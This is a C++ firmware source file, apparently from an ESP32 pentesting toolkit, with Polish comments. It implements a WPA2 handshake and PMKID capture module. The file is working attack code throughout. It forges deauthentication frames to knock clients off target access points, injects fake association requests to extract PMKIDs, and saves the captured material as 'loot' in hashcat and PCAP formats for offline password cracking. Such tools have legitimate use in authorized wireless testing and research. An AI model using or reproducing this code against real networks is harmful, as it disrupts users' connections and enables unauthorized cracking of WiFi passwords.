#include "modules/wifi/Handshake.h"

#include <ctype.h>
#include <SD.h>
#include <WiFi.h>
#include <esp_wifi.h>

#include "boruta_config.h"
#include "core/ModuleManager.h"
#include "ui/Theme.h"
#include "ui/Ui.h"
#include "core/i18n.h"

extern "C" int ieee80211_raw_frame_sanity_check(int32_t, int32_t, int32_t);

namespace boruta {

namespace {

// Stan przechwytu, wypełniany w callbacku promiscuous (kontekst zadania WiFi),
// czytany w głównym tasku. Chroniony spinlockiem (bufory o stałym rozmiarze).
portMUX_TYPE g_mux = portMUX_INITIALIZER_UNLOCKED;
uint8_t g_apBssid[6];

bool     g_pmkidGot = false;
uint8_t  g_pmkid[16];
uint8_t  g_pmkidSta[6];

bool     g_m1Got = false, g_m2Got = false;
uint8_t  g_anonce[32];
uint8_t  g_sta[6];
uint8_t  g_selfMac[6] = {0};   // nasz MAC — M1 skierowane DO nas (z PMKID-solicit) nie
                               // może zająć slotu 4-way (inaczej blokuje realnych klientów)
uint8_t  g_mic[16];
uint8_t  g_eapol2[256]; int g_eapol2Len = 0;   // ramka EAPOL z M2 (MIC wyzerowany)

// Surowe ramki 802.11 z M1/M2 — do eksportu PCAP (dowód + wejście dla hcxpcapngtool).
uint8_t  g_rawM1[400]; int g_rawM1Len = 0;
uint8_t  g_rawM2[400]; int g_rawM2Len = 0;

// Liczba unikalnych klientów (STA) widzianych dla tego AP w ramkach danych.
uint8_t  g_clients[16][6]; int g_clientCount = 0;

void noteClient(const uint8_t* sta) {
  if ((sta[0] & 0x01)) return;                  // multicast/broadcast pomijamy
  if (memcmp(sta, g_selfMac, 6) == 0) return;   // NASZ MAC (ramki z PMKID-solicit) != klient
  for (int i = 0; i < g_clientCount; ++i) if (memcmp(g_clients[i], sta, 6) == 0) return;
  if (g_clientCount < 16) memcpy(g_clients[g_clientCount++], sta, 6);
}

inline uint16_t be16(const uint8_t* p) { return (p[0] << 8) | p[1]; }

// Parsuje ramkę danych 802.11 w poszukiwaniu EAPOL-Key (WPA key frames).
void handleData(const uint8_t* p, int len) {
  if (len < 24) return;
  uint8_t fc0 = p[0];
  uint8_t subtype = (fc0 >> 4) & 0x0F;
  int hdr = 24;
  if (subtype & 0x08) hdr += 2;                 // QoS data -> +2
  // adresy
  uint8_t b1 = p[1];
  bool toDS = b1 & 0x01, fromDS = b1 & 0x02;
  const uint8_t* a1 = p + 4; const uint8_t* a2 = p + 10; const uint8_t* a3 = p + 16;
  const uint8_t *ap, *sta;
  if (toDS && !fromDS)      { ap = a1; sta = a2; }
  else if (!toDS && fromDS) { ap = a2; sta = a1; }
  else return;
  (void)a3;
  if (memcmp(ap, g_apBssid, 6) != 0) return;    // tylko nasz AP

  portENTER_CRITICAL(&g_mux);
  noteClient(sta);                              // zlicz klienta tego AP
  portEXIT_CRITICAL(&g_mux);

  const uint8_t* d = p + hdr;
  int dlen = len - hdr;
  if (dlen < 8) return;
  // LLC/SNAP: AA AA 03 00 00 00 88 8E (EAPOL)
  if (!(d[0] == 0xAA && d[1] == 0xAA && d[2] == 0x03 && d[6] == 0x88 && d[7] == 0x8E)) return;
  const uint8_t* e = d + 8;
  int elen = dlen - 8;
  if (elen < 4) return;
  // EAPOL: ver(1) type(1) len(2); type 3 = EAPOL-Key
  if (e[1] != 3) return;
  const uint8_t* key = e + 4;
  int keylen = elen - 4;
  if (keylen < 99) return;   // czytamy be16(key+97) i key data od key+99 — potrzeba >=99
  // EAPOL-Key: desc(1) keyinfo(2) keylen(2) replay(8) nonce(32) iv(16) rsc(8) id(8) mic(16) datalen(2) data
  uint16_t info = be16(key + 1);
  const uint8_t* nonce = key + 13;
  const uint8_t* mic = key + 81;
  uint16_t kdLen = be16(key + 97);
  const uint8_t* kd = key + 99;

  bool micSet = info & 0x0100;                  // MIC present
  bool ack = info & 0x0080;                      // z AP (ACK)

  portENTER_CRITICAL(&g_mux);
  if (ack && !micSet) {
    // M1 (AP->STA): ANonce + ewentualny PMKID w key data (RSN PMKID KDE).
    // UWAGA: M1 skierowane DO NAS (odpowiedź AP na nasz PMKID-solicit, sta==nasz MAC)
    // karmi TYLKO PMKID (niżej). NIE wolno mu zająć slotu 4-way, bo wtedy M2 realnego
    // klienta nie przejdzie parowania po STA i handshake nigdy się nie złapie.
    bool fromSelf = (memcmp(sta, g_selfMac, 6) == 0);
    if (!g_m1Got && !fromSelf) {
      memcpy(g_anonce, nonce, 32); memcpy(g_sta, sta, 6); g_m1Got = true;
      int c = len; if (c > (int)sizeof(g_rawM1)) c = sizeof(g_rawM1);
      memcpy(g_rawM1, p, c); g_rawM1Len = c;          // surowa M1 do PCAP
    }
    // szukaj PMKID KDE: DD len 00 0F AC 04 <16B pmkid>
    for (int i = 0; i + 22 <= kdLen && i + 22 <= keylen - 99; ++i) {   // KDE: DD len +20B; memcpy czyta kd[i+6..i+21]
      if (kd[i] == 0xDD && kd[i+2]==0x00 && kd[i+3]==0x0F && kd[i+4]==0xAC && kd[i+5]==0x04) {
        memcpy(g_pmkid, kd + i + 6, 16); memcpy(g_pmkidSta, sta, 6); g_pmkidGot = true; break;
      }
    }
  } else if (!ack && micSet) {
    // M2 (STA->AP): SNonce + MIC. Przyjmujemy TYLKO M2 od TEGO SAMEGO klienta co M1
    // (g_sta ustawione przy M1) — inaczej para ANONCE(M1)+MIC(M2) z różnych wymian
    // da zły MIC i aircrack/hashcat pokaże "0 handshake" mimo zapisanych ramek.
    if (g_m1Got && !g_m2Got && memcmp(sta, g_sta, 6) == 0) {
      memcpy(g_mic, mic, 16);
      int cp = elen; if (cp > (int)sizeof(g_eapol2)) cp = sizeof(g_eapol2);
      memcpy(g_eapol2, e, cp); g_eapol2Len = cp;
      // wyzeruj MIC w kopii (offset: 4 nagłówek EAPOL + 81 w key)
      if (cp >= 4 + 81 + 16) memset(g_eapol2 + 4 + 81, 0, 16);
      int c = len; if (c > (int)sizeof(g_rawM2)) c = sizeof(g_rawM2);
      memcpy(g_rawM2, p, c); g_rawM2Len = c;          // surowa M2 do PCAP
      g_m2Got = true;
    }
  }
  portEXIT_CRITICAL(&g_mux);
}

void promiscCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_DATA) return;
  auto* pk = (wifi_promiscuous_pkt_t*)buf;
  handleData(pk->payload, pk->rx_ctrl.sig_len);
}

String hex(const uint8_t* p, int n) {
  static const char* h = "0123456789abcdef";
  String s; s.reserve(n*2);
  for (int i=0;i<n;++i){ s+=h[p[i]>>4]; s+=h[p[i]&0xF]; }
  return s;
}

// Unikatowa nazwa pliku per sieć: hs_<ssid>_<3 ostatnie bajty BSSID>.22000
String capturePath(const TargetAP& ap) {
  String s;
  for (size_t i = 0; i < ap.ssid.length() && s.length() < 16; ++i) {
    char c = ap.ssid[i];
    s += (isalnum((unsigned char)c) || c == '-' || c == '_') ? c : '_';
  }
  if (s.isEmpty()) s = "net";
  char tail[8];
  snprintf(tail, sizeof(tail), "%02X%02X%02X", ap.bssid[3], ap.bssid[4], ap.bssid[5]);
  return String(BORUTA_DIR_LOOT) + "/hs_" + s + "_" + tail + ".22000";
}

String pcapPath(const TargetAP& ap) {
  String p = capturePath(ap);
  p.replace(".22000", ".pcap");
  return p;
}

inline void le32(File& f, uint32_t v) { uint8_t b[4]={(uint8_t)v,(uint8_t)(v>>8),(uint8_t)(v>>16),(uint8_t)(v>>24)}; f.write(b,4); }
inline void le16(File& f, uint16_t v) { uint8_t b[2]={(uint8_t)v,(uint8_t)(v>>8)}; f.write(b,2); }

// Zapis rekordu PCAP (ts + długości + ramka).
void pcapRec(File& f, const uint8_t* data, int len) {
  uint32_t ms = millis();
  le32(f, ms / 1000); le32(f, (ms % 1000) * 1000);   // ts_sec, ts_usec
  le32(f, len); le32(f, len);                        // incl_len, orig_len
  f.write(data, len);
}

}  // namespace

void Handshake::onEnter() {
  // Cele = WSZYSTKIE zaznaczone AP (rotacja po kolei). Brak -> komunikat.
  targets_.clear();
  for (auto& a : TargetStore::instance().aps())
    if (a.selected) targets_.push_back(a);
  haveTarget_ = !targets_.empty();
  curIdx_ = 0;
  capturedCount_ = 0;

  if (!haveTarget_) return;
  WiFi.mode(WIFI_MODE_STA);
  esp_wifi_start();
  esp_wifi_get_mac(WIFI_IF_STA, selfMac_);            // nadawca ramek auth/assoc (PMKID solicit)
  memcpy(g_selfMac, selfMac_, 6);                     // callback: odfiltruj nasze solicit-M1 z 4-way
  esp_wifi_set_promiscuous(true);
  wifi_promiscuous_filter_t f = {}; f.filter_mask = WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&f);
  esp_wifi_set_promiscuous_rx_cb(&promiscCb);
  focusTarget(0);
  lastSwitch_ = millis();
}

// Ustaw bieżący cel: przestaw kanał, wyczyść stan łapania (bufory są dla 1 AP naraz).
void Handshake::focusTarget(int idx) {
  curIdx_ = idx;
  const TargetAP& ap = targets_[curIdx_];
  portENTER_CRITICAL(&g_mux);
  g_pmkidGot = g_m1Got = g_m2Got = false; g_eapol2Len = 0; g_clientCount = 0;
  g_rawM1Len = g_rawM2Len = 0;
  memcpy(g_apBssid, ap.bssid, 6);
  portEXIT_CRITICAL(&g_mux);
  esp_wifi_set_channel(ap.channel > 0 ? ap.channel : 1, WIFI_SECOND_CHAN_NONE);
  savedP_ = savedH_ = false;
  lastDeauth_ = 0;
  lastSolicit_ = 0;   // natychmiastowy solicit na nowym celu (bez czekania na okno 2,5 s)
}

void Handshake::onExit() {
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
}

void Handshake::deauthBurst() {
  const TargetAP& ap = targets_[curIdx_];
  // Ramka deauth: addr1=cel, addr2=AP, addr3=AP, reason 0x07.
  uint8_t fr[26] = {0xC0,0x00,0x00,0x00, 0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,
                    0,0,0,0,0,0, 0,0,0,0,0,0, 0x00,0x00, 0x07,0x00};
  memcpy(fr+10, ap.bssid, 6); memcpy(fr+16, ap.bssid, 6);

  // 1) broadcast (jak dotąd)
  memset(fr + 4, 0xFF, 6);
  for (int i = 0; i < 2; ++i) esp_wifi_80211_tx(WIFI_IF_STA, fr, sizeof(fr), false);

  // 2) CELOWANY unicast do klientów tego AP — broadcast bywa ignorowany (sterownik/PMF),
  //    a unicast do konkretnej STA skuteczniej wymusza reassoc -> M2. Klienci: widziani
  //    przez promiscuous (g_clients) + znani z TargetStore.
  uint8_t cl[16][6]; int nc;
  portENTER_CRITICAL(&g_mux); nc = g_clientCount; memcpy(cl, g_clients, sizeof(cl)); portEXIT_CRITICAL(&g_mux);
  for (int i = 0; i < nc; ++i) {
    memcpy(fr + 4, cl[i], 6);
    for (int k = 0; k < 2; ++k) esp_wifi_80211_tx(WIFI_IF_STA, fr, sizeof(fr), false);
  }
  for (auto& s : TargetStore::instance().stations()) {
    if (memcmp(s.ap_bssid, ap.bssid, 6) != 0) continue;
    bool dup = false; for (int i = 0; i < nc; ++i) if (memcmp(cl[i], s.mac, 6) == 0) { dup = true; break; }
    if (dup) continue;
    memcpy(fr + 4, s.mac, 6);
    for (int k = 0; k < 2; ++k) esp_wifi_80211_tx(WIFI_IF_STA, fr, sizeof(fr), false);
  }
}

// Clientless PMKID (hcxdumptool-style): sami asocjujemy się do AP (auth open + assoc
// z RSN IE WPA2-PSK). RSN-owy AP odsyła M1 z PMKID KDE JESZCZE przed weryfikacją PSK —
// łapiemy go w promiscuous (handleData). Działa na AP BEZ klientów (gdzie deauth nie ma
// kogo kopnąć). EKSPERYMENTALNE: iniekcja mgmt — jeśli AP odrzuci ramki, po prostu brak
// PMKID (bez szkody). addr2 = nasz MAC, więc odpowiedzi trafiają na kanał i do sniffera.
void Handshake::solicitPmkid() {
  const TargetAP& ap = targets_[curIdx_];

  // --- auth request (open system, seq 1) ---
  uint8_t au[30] = {
    0xB0,0x00, 0x00,0x00,
    0,0,0,0,0,0,  0,0,0,0,0,0,  0,0,0,0,0,0,
    0x00,0x00,
    0x00,0x00,  0x01,0x00,  0x00,0x00 };
  memcpy(au + 4,  ap.bssid, 6);      // addr1 = AP
  memcpy(au + 10, selfMac_, 6);      // addr2 = my
  memcpy(au + 16, ap.bssid, 6);      // addr3 = AP
  esp_wifi_80211_tx(WIFI_IF_STA, au, sizeof(au), false);
  delay(20);

  // --- association request (SSID + rates + RSN IE WPA2-PSK/CCMP) ---
  uint8_t b[128]; int p = 0;
  b[p++]=0x00; b[p++]=0x00;  b[p++]=0x00; b[p++]=0x00;      // FC assoc-req + duration
  memcpy(b+p, ap.bssid,6); p+=6;                            // addr1 = AP
  memcpy(b+p, selfMac_,6); p+=6;                            // addr2 = my
  memcpy(b+p, ap.bssid,6); p+=6;                            // addr3 = AP
  b[p++]=0x00; b[p++]=0x00;                                 // seq
  b[p++]=0x31; b[p++]=0x04;                                 // capability (ESS+Privacy+short)
  b[p++]=0x0A; b[p++]=0x00;                                 // listen interval
  int sl = targets_[curIdx_].ssid.length(); if (sl > 32) sl = 32;   // SSID IE
  b[p++]=0x00; b[p++]=(uint8_t)sl;
  memcpy(b+p, targets_[curIdx_].ssid.c_str(), sl); p+=sl;
  static const uint8_t rates[]={0x01,0x08,0x82,0x84,0x8b,0x96,0x24,0x30,0x48,0x6c};
  memcpy(b+p, rates, sizeof(rates)); p+=sizeof(rates);
  static const uint8_t rsn[]={0x30,0x14,0x01,0x00, 0x00,0x0f,0xac,0x04,
                              0x01,0x00,0x00,0x0f,0xac,0x04, 0x01,0x00,0x00,0x0f,0xac,0x02, 0x00,0x00};
  memcpy(b+p, rsn, sizeof(rsn)); p+=sizeof(rsn);
  esp_wifi_80211_tx(WIFI_IF_STA, b, p, false);
}

void Handshake::tick(uint32_t now) {
  if (!haveTarget_) return;

  bool p, h; int nClients;
  portENTER_CRITICAL(&g_mux); p = g_pmkidGot; h = (g_m1Got && g_m2Got); nClients = g_clientCount; portEXIT_CRITICAL(&g_mux);

  // zapis gdy komplet dla bieżącego celu (+ beep przez notifyLoot w save*)
  if (p && !savedP_) { savedP_ = true; ++capturedCount_; savePmkid(); }
  if (h && !savedH_) { savedH_ = true; if (!p) ++capturedCount_; saveEapol(); }

  // Deauth biegnie dopóki nie mamy 4-WAY (h). PMKID (nawet z naszego solicit) NIE może
  // go gasić — inaczej realny klient nie jest zrzucany i handshake nigdy nie dochodzi.
  if (autoDeauth_ && now - lastDeauth_ > 3000) {
    lastDeauth_ = now;
    if (!h) deauthBurst();
  }

  // Clientless PMKID: solicytacja dopóki brak PMKID (działa też bez klientów). Równolegle
  // do pogoni za handshake — to bonus, nie zamiennik.
  if (pmkidSolicit_ && !p && now - lastSolicit_ > 2500) {
    lastSolicit_ = now;
    solicitPmkid();
  }

  // Rotacja celów (wiele AP): szybko gdy wyczerpane — mamy 4-way, ALBO PMKID i brak
  // klientów (nie ma skąd wziąć handshake). Inaczej dłuższy dwell (dajemy czas 4-way),
  // z twardym capem, by nie utknąć na AP bez dokończonego handshake.
  bool done = savedH_ || (savedP_ && nClients == 0);
  uint32_t dwell = done ? 1500 : 10000;
  if (targets_.size() > 1 && now - lastSwitch_ > dwell) {
    focusTarget((curIdx_ + 1) % targets_.size());
    lastSwitch_ = now;
  }

  if (now - lastDraw_ > 500) { lastDraw_ = now; if (mgr_) mgr_->invalidate(); }
}

// Otwórz plik loot z jednokrotnym remountem SD. Po intensywnym WiFi karta na tej
// płytce bywa "zombie" (pierwszy open zawodzi) — bez retry złapany materiał ginął
// po cichu. Przy nieudanym open próbujemy sdRemount() i otwieramy ponownie.
static File openLootRetry(const String& path, const char* mode) {
  File f = SD.open(path, mode);
  if (!f && Hal::instance().sdRemount()) f = SD.open(path, mode);
  return f;
}

void Handshake::savePmkid() {
  if (!Hal::instance().sdReady()) return;
  uint8_t pm[16], sta[6]; portENTER_CRITICAL(&g_mux); memcpy(pm,g_pmkid,16); memcpy(sta,g_pmkidSta,6); portEXIT_CRITICAL(&g_mux);
  String essid = hex((const uint8_t*)targets_[curIdx_].ssid.c_str(), targets_[curIdx_].ssid.length());
  // WPA*01*PMKID*MAC_AP*MAC_STA*ESSID***
  String line = "WPA*01*" + hex(pm,16) + "*" + hex(targets_[curIdx_].bssid,6) + "*" + hex(sta,6) + "*" + essid + "***";
  Hal::instance().ensureDir(BORUTA_DIR_LOOT);
  String path = capturePath(targets_[curIdx_]);
  File f = openLootRetry(path, FILE_APPEND);
  if (f) { f.println(line); f.close(); savedFile_ = path.substring(path.lastIndexOf('/') + 1); Hal::instance().notifyLoot(); }
  savePcap();
}

void Handshake::saveEapol() {
  if (!Hal::instance().sdReady()) return;
  uint8_t an[32], mic[16], sta[6], eap[256]; int el;
  portENTER_CRITICAL(&g_mux);
  memcpy(an,g_anonce,32); memcpy(mic,g_mic,16); memcpy(sta,g_sta,6);
  el=g_eapol2Len; memcpy(eap,g_eapol2,el);
  portEXIT_CRITICAL(&g_mux);
  String essid = hex((const uint8_t*)targets_[curIdx_].ssid.c_str(), targets_[curIdx_].ssid.length());
  // WPA*02*MIC*MAC_AP*MAC_STA*ESSID*ANONCE*EAPOL(M2)*MESSAGEPAIR
  // messagepair 00 = M1+M2, EAPOL z M2 (mamy ANONCE z M1 + EAPOL/MIC z M2).
  String line = "WPA*02*" + hex(mic,16) + "*" + hex(targets_[curIdx_].bssid,6) + "*" + hex(sta,6) + "*" +
                essid + "*" + hex(an,32) + "*" + hex(eap,el) + "*00";
  Hal::instance().ensureDir(BORUTA_DIR_LOOT);
  String path = capturePath(targets_[curIdx_]);
  File f = openLootRetry(path, FILE_APPEND);
  if (f) { f.println(line); f.close(); savedFile_ = path.substring(path.lastIndexOf('/') + 1); Hal::instance().notifyLoot(); }
  savePcap();
}

// Zapis surowych ramek EAPOL (M1/M2) do PCAP (linktype 105 = IEEE 802.11).
// Nadpisuje plik per sieć — ostatni zapis zawiera komplet złapanych ramek.
void Handshake::savePcap() {
  if (!Hal::instance().sdReady()) return;
  uint8_t m1[400], m2[400]; int l1, l2;
  portENTER_CRITICAL(&g_mux);
  l1 = g_rawM1Len; l2 = g_rawM2Len;
  portEXIT_CRITICAL(&g_mux);
  if (l1 < 0) l1 = 0; else if (l1 > (int)sizeof(m1)) l1 = sizeof(m1);
  if (l2 < 0) l2 = 0; else if (l2 > (int)sizeof(m2)) l2 = sizeof(m2);
  if (l1 == 0 && l2 == 0) return;
  // Ramki M1/M2 są już zamrożone (g_m1Got/g_m2Got), callback ich nie nadpisze —
  // kopiujemy POZA sekcją krytyczną, nie trzymając spinlocka na ~800 B.
  memcpy(m1, g_rawM1, l1);
  memcpy(m2, g_rawM2, l2);

  Hal::instance().ensureDir(BORUTA_DIR_LOOT);
  String path = pcapPath(targets_[curIdx_]);
  SD.remove(path);                                   // świeży plik
  File f = openLootRetry(path, FILE_WRITE);
  if (!f) return;
  // globalny nagłówek PCAP (LE): magic a1b2c3d4, v2.4, snaplen 65535, net=105
  le32(f, 0xa1b2c3d4); le16(f, 2); le16(f, 4);
  le32(f, 0); le32(f, 0); le32(f, 65535); le32(f, 105);
  if (l1 > 0) pcapRec(f, m1, l1);
  if (l2 > 0) pcapRec(f, m2, l2);
  f.close();
}

void Handshake::handleKey(const InputEvent& ev) {
  if (ev.key == Key::Back) { if (mgr_) mgr_->pop(); return; }
  if (ev.key == Key::Char && ev.ch == 'd') autoDeauth_ = !autoDeauth_;
  if (ev.key == Key::Char && ev.ch == 'p') pmkidSolicit_ = !pmkidSolicit_;
}

void Handshake::draw(M5GFX& g) {
  auto& hal = Hal::instance();
  ui::drawStatusBar(g, "WiFi / Handshake", hal.sdReady(), hal.batteryLevel(), hal.isCharging());
  const int top = theme::STATUS_H + 2;
  g.setTextSize(1); g.setTextDatum(top_left);   // anty-migotanie: bez pełnego fillRect

  if (!haveTarget_) {
    g.setTextColor(theme::WARN, theme::BG);
    g.drawString(tr("Zaznacz AP (spacja) w skanerze"), 6, top + 8);
    ui::drawKeyHints(g, "[`]Wstecz");
    return;
  }

  bool p,m1,m2; int clients;
  portENTER_CRITICAL(&g_mux); p=g_pmkidGot; m1=g_m1Got; m2=g_m2Got; clients=g_clientCount; portEXIT_CRITICAL(&g_mux);
  int y = top;
  auto line=[&](const char* l,const String& v,uint16_t c=theme::FG){ ui::drawField(g, y, l, v, c, 86); y+=12; };
  String ss = targets_[curIdx_].ssid; if (ss.length()>16) ss=ss.substring(0,16);
  char cel[28]; snprintf(cel, sizeof(cel), "%s (%d/%d)", ss.c_str(), curIdx_ + 1, (int)targets_.size());
  line("Cel", cel, theme::ACCENT);
  line("Kanal", String(targets_[curIdx_].channel));
  line("Klienci", String(clients), clients?theme::FG:theme::DIM);
  line("PMKID", p ? "ZLAPANY" : "-", p?theme::OK:theme::DIM);
  line("M1", m1 ? "tak" : "-", m1?theme::OK:theme::DIM);
  line("M2 (MIC)", m2 ? "tak" : "-", m2?theme::OK:theme::DIM);
  line("Deauth/PMKID", String(autoDeauth_ ? "ON" : "off") + "/" + (pmkidSolicit_ ? "ON" : "off"),
       (autoDeauth_ || pmkidSolicit_) ? theme::OK : theme::DIM);
  line("Zlapane", String(capturedCount_) + "/" + String((int)targets_.size()),
       capturedCount_ ? theme::OK : theme::DIM);
  if (savedFile_.length()) {
    String sf = savedFile_; if (sf.length() > 30) sf = sf.substring(0, 30);
    ui::drawStatusWord(g, y, (String("> ") + sf).c_str(), theme::OK, 34);
  }

  ui::drawKeyHints(g, "[`]Wstecz|[D]deauth [P]PMKID");
}

}  // namespace boruta
